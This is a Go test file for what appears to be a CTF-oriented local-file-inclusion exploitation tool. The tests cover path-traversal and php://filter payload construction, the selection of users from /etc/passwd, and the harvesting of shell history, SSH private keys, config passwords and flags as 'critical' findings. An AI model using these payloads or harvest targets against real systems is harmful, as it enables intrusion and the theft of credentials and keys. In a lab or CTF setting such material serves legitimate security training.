package main

import (
	"strings"
	"testing"
)

const passwdDoDesafio12 = `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
mysql:x:101:101:MySQL Server,,,:/nonexistent:/bin/false
masteruser:x:1000:1000::/home/masteruser:/bin/sh
`

func TestUsuariosDeSoPegaHomeReal(t *testing.T) {
	us := usuariosDe(passwdDoDesafio12)
	if len(us) != 2 {
		t.Fatalf("esperava root e masteruser, veio %d: %+v", len(us), us)
	}
	nomes := map[string]string{}
	for _, u := range us {
		nomes[u.Nome] = u.Home
	}
	if nomes["masteruser"] != "/home/masteruser" {
		t.Fatalf("home do masteruser errado: %q", nomes["masteruser"])
	}
	if nomes["root"] != "/root" {
		t.Fatalf("root tem de entrar mesmo com uid 0: %+v", us)
	}
	for _, ruim := range []string{"www-data", "nobody", "_apt", "mysql", "daemon"} {
		if _, ok := nomes[ruim]; ok {
			t.Fatalf("conta de sistema %q não devia entrar na colheita", ruim)
		}
	}
}

func TestArquivosDoUsuarioCobreHistoricoEChave(t *testing.T) {
	alvos := arquivosDoUsuario("/home/masteruser")
	precisa := []string{
		"/home/masteruser/.bash_history",
		"/home/masteruser/.ssh/id_rsa",
		"/home/masteruser/flag.txt",
	}
	for _, p := range precisa {
		achou := false
		for _, a := range alvos {
			if a == p {
				achou = true
				break
			}
		}
		if !achou {
			t.Fatalf("a lista por home não cobre %s", p)
		}
	}
}

func TestCaminhosCitadosExtraiOAlvoDoHistorico(t *testing.T) {
	hist := "cat /home/masteruser/flag.txt\n"
	got := caminhosCitados(hist)
	if len(got) != 1 || got[0] != "/home/masteruser/flag.txt" {
		t.Fatalf("esperava /home/masteruser/flag.txt, veio %+v", got)
	}
}

func TestCaminhosCitadosDescartaBinarioEBiblioteca(t *testing.T) {
	got := caminhosCitados(passwdDoDesafio12)
	for _, p := range got {
		if strings.HasPrefix(p, "/bin/") || strings.HasPrefix(p, "/usr/sbin/") ||
			strings.HasPrefix(p, "/usr/bin/") {
			t.Fatalf("caminho de binário não devia entrar na onda 2: %q", p)
		}
	}
	achouHome := false
	for _, p := range got {
		if p == "/home/masteruser" || strings.HasPrefix(p, "/home/masteruser/") {
			achouHome = true
		}
	}
	_ = achouHome
}

func TestSegredosEmReconheceFlagChaveESenha(t *testing.T) {
	fs := segredosEm("/home/masteruser/flag.txt", "CS{L0c3l_F1l3_1nclus10n}\n")
	if len(fs) != 1 || fs[0]["ftype"] != "lfi-flag" {
		t.Fatalf("flag não virou achado: %+v", fs)
	}
	if fs[0]["sev"] != "crit" {
		t.Fatalf("flag lida tem de ser crit, veio %v", fs[0]["sev"])
	}

	fs = segredosEm("/home/u/.ssh/id_rsa", "-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n")
	if len(fs) != 1 || fs[0]["ftype"] != "lfi-chave-privada" {
		t.Fatalf("chave privada não virou achado: %+v", fs)
	}

	fs = segredosEm("/var/www/html/config.php", "<?php\n$db_password = 'Segredo123';\n")
	if len(fs) != 1 || fs[0]["ftype"] != "lfi-credencial" {
		t.Fatalf("credencial não virou achado: %+v", fs)
	}

	if fs := segredosEm("/etc/hostname", "54ca51f02ea5\n"); len(fs) != 0 {
		t.Fatalf("arquivo banal não pode virar achado: %+v", fs)
	}
}

func TestValorParaHerdaATravessiaConfirmada(t *testing.T) {
	c := &colheita{prefixo: "../../../../"}
	if got := c.valorPara("/home/masteruser/flag.txt"); got != "../../../../home/masteruser/flag.txt" {
		t.Fatalf("travessia não foi herdada: %q", got)
	}
	abs := &colheita{prefixo: "/"}
	if got := abs.valorPara("/etc/passwd"); got != "/etc/passwd" {
		t.Fatalf("caminho absoluto não devia ganhar prefixo: %q", got)
	}
	filtro := &colheita{prefixo: "../", filtro: true}
	if got := filtro.valorPara("/etc/passwd"); got != "php://filter/convert.base64-encode/resource=../etc/passwd" {
		t.Fatalf("wrapper php://filter não foi remontado: %q", got)
	}
}

func TestMelhorParaColheitaPreferePasswdEIgnoraCandidata(t *testing.T) {
	pt := ponto{Tipo: "query", Nome: "id"}
	conf := map[string]resultado{
		"query:id|candidata": {Ponto: pt, Candidata: true,
			Pay: payload{Valor: "../../etc/passwd", Prefixo: "../../"}},
		"query:id": {Ponto: pt, Pay: payload{Valor: "/proc/self/environ", Prefixo: "/"}},
		"query:x":  {Ponto: ponto{Tipo: "query", Nome: "x"}, Pay: payload{Valor: "../../../etc/passwd", Prefixo: "../../../"}},
	}
	r, ok := melhorParaColheita(conf)
	if !ok {
		t.Fatal("havia confirmado e a escolha falhou")
	}
	if !strings.Contains(r.Pay.Valor, "etc/passwd") {
		t.Fatalf("devia preferir quem leu o passwd, veio %q", r.Pay.Valor)
	}
	if r.Candidata {
		t.Fatal("candidata não pode ser escolhida para a colheita")
	}

	so := map[string]resultado{"query:id|candidata": {Ponto: pt, Candidata: true}}
	if _, ok := melhorParaColheita(so); ok {
		t.Fatal("só candidata: a colheita não pode começar")
	}
}
